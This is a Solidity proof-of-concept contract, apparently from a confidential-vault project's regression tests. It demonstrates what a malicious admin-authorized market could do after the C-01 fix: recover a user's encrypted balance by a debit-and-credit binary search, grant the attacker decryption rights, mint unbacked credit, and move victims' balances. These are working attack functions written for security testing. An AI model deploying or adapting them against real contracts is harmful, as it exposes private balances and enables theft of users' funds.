// SPDX-License-Identifier: MIT
pragma solidity ^0.8.27;

import {FHE, euint64} from "@fhevm/solidity/lib/FHE.sol";
import {ZamaBscConfig} from "@fhevm/solidity/config/ZamaConfig.sol";

import {ICubraVault} from "../../contracts/interfaces/ICubraVault.sol";

/// @title Challenge proof of concept (test-only, never deployed): what ANY contract the vault admin authorizes
/// with `CubraVault.setMarket` can do to every user's balance. `debit` and `credit` trust an authorized market
/// completely: no per-user consent, no limit, no delay.
/// - `probe` + `reveal`: learn a user's exact vault balance and hand it to an address of the admin's choice
///   (which then user-decrypts it through the KMS), while leaving the balance unchanged.
/// - `mint`: credit a balance out of nothing; `withdraw` then pays it from other users' cUSDC.
/// - `take`: move a user's whole balance to another account.
/// Since the C-01 fix (CubraVault.bindMarkets: one markets contract, bound once, no owner afterwards) every one of
/// these reverts against a deployed vault; test/challenge/AdminPower.ts keeps it as the attacker in its regression
/// tests (and binds it to a throwaway vault to simulate an under-funded vault for M-03).
contract EvilMarket is ZamaBscConfig {
    ICubraVault public immutable vault;
    address public immutable attacker;

    /// victim => the victim's balance as learned so far (bits above the next probe).
    mapping(address victim => euint64) public learned;

    constructor(ICubraVault vault_, address attacker_) {
        vault = vault_;
        attacker = attacker_;
    }

    /// Binary search on the victim's balance, `count` bits per transaction starting at bit `fromBit` and going
    /// down. Each probe asks the vault to debit (learned + 2^bit): the vault's select() moves either that amount
    /// or 0, which says whether the balance covers it. The probe is credited back at once, so the victim's balance
    /// is the same at the end of every transaction (only its handle changes).
    function probe(address victim, uint8 fromBit, uint8 count) external {
        euint64 acc = learned[victim];
        if (!FHE.isInitialized(acc)) acc = FHE.asEuint64(0);
        for (uint8 i = 0; i < count; i++) {
            uint8 bit = fromBit - i;
            euint64 ask = FHE.add(acc, uint64(1) << bit);
            FHE.allowTransient(ask, address(vault));
            euint64 got = vault.debit(victim, ask);
            FHE.allowTransient(got, address(vault));
            vault.credit(victim, got);
            acc = FHE.select(FHE.eq(got, ask), ask, acc);
        }
        FHE.allowThis(acc);
        learned[victim] = acc;
    }

    /// Gives `attacker` (say, a team EOA) the right to user-decrypt the victim's learned balance.
    function reveal(address victim) external {
        FHE.allow(learned[victim], attacker);
    }

    /// Credits `to` with `amount` that never reached the vault.
    function mint(address to, uint64 amount) external {
        euint64 a = FHE.asEuint64(amount);
        FHE.allowTransient(a, address(vault));
        vault.credit(to, a);
    }

    /// Moves up to `amount` of `victim`'s balance to `to`.
    function take(address victim, address to, uint64 amount) external {
        euint64 a = FHE.asEuint64(amount);
        FHE.allowTransient(a, address(vault));
        euint64 got = vault.debit(victim, a);
        FHE.allowTransient(got, address(vault));
        vault.credit(to, got);
    }
}
